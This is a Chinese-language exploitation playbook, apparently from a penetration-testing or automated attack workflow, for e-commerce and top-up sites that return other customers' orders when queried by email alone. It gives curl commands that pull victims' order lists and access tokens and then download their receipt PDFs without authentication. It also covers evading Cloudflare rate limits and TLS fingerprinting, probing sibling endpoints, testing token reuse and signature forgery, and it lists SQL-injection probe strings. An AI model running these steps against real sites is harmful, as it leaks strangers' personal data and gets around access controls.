## 适用条件
目标为「零鉴权按 email 查询订单」的代充/电商站，订单列表对象里带 `<xxx>AccessToken` 类下载凭证。判据：列表接口只需一个业务标识（email/手机号）即可返回他人订单对象。

## 检测与利用（两步，零凭据）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 1) 拉订单，取 token（cursor 翻页，页间 >=4s 防 Cloudflare 1015）
curl -sS --noproxy '*' -H 'Content-Type: application/json' -A "$UA" \
  -d '{"email":"<victim@example.com>","filter":"all"}' https://<host>/api/payment/list
# 2) 凭 token 零 Cookie 下载 PDF
curl -sS --noproxy '*' -A "$UA" -D hdr.txt \
  "https://<host>/api/orders/<orderId>/receipt?access=<token>" -o r.pdf
```
阴性对照必须做：同 URL 去掉 `access` 参数（本例 403 96B），否则无法证明 token 是唯一门禁。

## PDF 文本抽取（无第三方库）
`/Producer (Skia/PDF m152)` 说明是 headless Chrome 生成，字体为 LiberationSans 子集 + `/ToUnicode` CMap。无 pdfminer 时自写：遍历 `\d+ 0 obj` → `stream...endstream` → `zlib.decompress` → 解析 `beginbfchar`/`beginbfrange`（4 位 hex 码位）→ 匹配 `[..]TJ`/`<hex>Tj`。中文需靠 CMap 映射，直接 latin-1 解会乱码。

## 利用边界（先测这三条，避免高估）
1. **跨单复用**：拿 A 单 token 读 B 单 → 通常 403；若 200 则影响面直接放大到「任意 orderId 通读」。
2. **伪签**：改 payload 里的 orderId 保留原 HMAC → 403 说明签名覆盖 payload；TTL 常被误判（本例原记录写"48 年"，实为 10 分钟），务必用 `date -u` + token 内 `expiresAt` 换算核对。
3. **兄弟端点**：`/api/orders/{id}/{delivery,content,account,detail,invoice,...}` 逐个探，全 404 则无交付物读取面。

## 坑
- Python `urllib` 会因 TLS 指纹被 Cloudflare 判掉（`SSL: UNEXPECTED_EOF_WHILE_READING`），必须用 curl。
- 参数注入面常被严格正则拦住：email 类字段测 `'`/`OR 1=1`/`%`/`*`/null/数组/RFC5322 quoted 基本全 400，不要在这上面耗轮次。
- 别把「能下 PDF」写成「拿到服务器/数据库权限」：纯读取型 PII 泄露不含写入、命令执行、配置、凭据，无法推进这类主线目标。